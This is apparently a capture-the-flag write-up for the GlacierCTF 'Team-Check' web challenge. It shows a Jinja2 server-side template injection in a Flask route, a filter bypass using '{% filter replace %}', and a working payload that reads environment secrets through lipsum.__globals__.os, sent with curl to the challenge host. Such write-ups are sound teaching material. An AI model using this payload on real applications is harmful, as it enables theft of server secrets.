# [Team-Check](https://play.glacierctf.com/challenges#Team-Check-33)

Lately, a lot of teams have started to use AI.
We built a small webapplication to check if people use it for CTFs

## Step 1: Extract the archive

Work in a fresh, empty directory.

```bash
tar xzf team-check.tar.gz
cd team-check
find . -type f
```

```
./requirements.txt
./Dockerfile
./flag.txt
./deploy.sh
./sha256sum
./entrypoint.sh
./deploy.bat
./src/app.py
./src/templates/index.html
```

## Step 2: Find where the flag lives

```bash
cat Dockerfile entrypoint.sh requirements.txt
```

The relevant lines:

```dockerfile
COPY flag.txt /flag.txt
```

```sh
export FLAG=$(cat /flag.txt)
/usr/bin/stdbuf -i0 -o0 -e0 /app/app.py
```

```
Flask==3.0.3
waitress==3.0.0
```

The flag is in `/flag.txt` and also in the `FLAG` environment variable of the Python process.

## Step 3: Read the vulnerable route

```bash
cat src/app.py
```

```python
@app.route('/check_team')
def challenge():
    team_name = flask.request.args.get("teamname")
    if not team_name:
        return render_template('index.html')

    # Security-Checks
    if "{{" in team_name or "}}" in team_name:
        return render_template('index.html')

    team_msg = flask.render_template_string(
        f"We are unsure if {team_name} has used AI in the past."
    )
    info_color = "info"

    if team_name in AT_TEAMS:
        team_msg = f"We don't think that {team_name} has used AI in the past"
        info_color = "success"

    elif team_name in LOSTEAMS:
        team_msg = f"Yes, {team_name} has has used AI in the past!"
        info_color = "danger"

    return render_template(
        'index.html', team_msg=team_msg, info_color=info_color
    )
```

The `teamname` query parameter is inserted with an f-string into the template source, and that string is passed to `render_template_string`. Anything Jinja2 syntax in the team name gets executed on the server.

For any name that is not in `AT_TEAMS` or `LOSTEAMS`, the rendered result stays in `team_msg`, and `index.html` prints it:

```bash
cat src/templates/index.html | grep team_msg
```

```html
{% if team_msg and info_color %}
<h3 class="alert {{info_color}}">{{ team_msg }}</h3>
```

So whatever our injected template outputs appears inside the `<h3>` on the page.

## Step 4: Get around the filter

The filter only rejects `{{` and `}}`, which are expression tags. Jinja2 statement tags `{% ... %}` are not blocked.

Statement tags normally do not print anything, but the `{% filter %}` block does: it renders its body and then passes the result through a filter. The filter's arguments can be any Jinja2 expression. Using the built-in `replace` filter, we can replace a placeholder character in the body with the value of an expression:

```
{% filter replace("A", EXPRESSION) %}A{% endfilter %}
```

This outputs the value of `EXPRESSION`.

To reach `os.environ`, use the `lipsum` global that Flask/Jinja2 puts in every template. It is a plain Python function, so `lipsum.__globals__` is the module namespace of `jinja2.utils`, which has `os` imported. That gives `lipsum.__globals__.os.environ.FLAG`.

Final payload:

```
{% filter replace("A", lipsum.__globals__.os.environ.FLAG) %}A{% endfilter %}
```

## Step 5: Test the payload locally

Create a venv with the same Flask version and render the same f-string the app uses, with a test flag in the environment:

```bash
python3 -m venv /tmp/tv
/tmp/tv/bin/pip install Flask==3.0.3
FLAG='gctf{test_flag}' /tmp/tv/bin/python -I -c '
import flask
app = flask.Flask("x")
with app.app_context():
    p = "{% filter replace(\"A\", lipsum.__globals__.os.environ.FLAG) %}A{% endfilter %}"
    print(flask.render_template_string(f"We are unsure if {p} has used AI"))
'
```

```
We are unsure if gctf{test_flag} has used AI
```

The payload works and contains no `{{` or `}}`.

## Step 6: Send it to the live target

`curl -G` with `--data-urlencode` puts the payload in the query string and URL-encodes it (spaces, quotes, braces, `%`).

```bash
curl -s -G 'https://teamcheck.web.glacierctf.com/check_team' \
  --data-urlencode 'teamname={% filter replace("A", lipsum.__globals__.os.environ.FLAG) %}A{% endfilter %}' \
  | grep -o 'gctf{[^}]*}'
```

```
gctf{*}
```
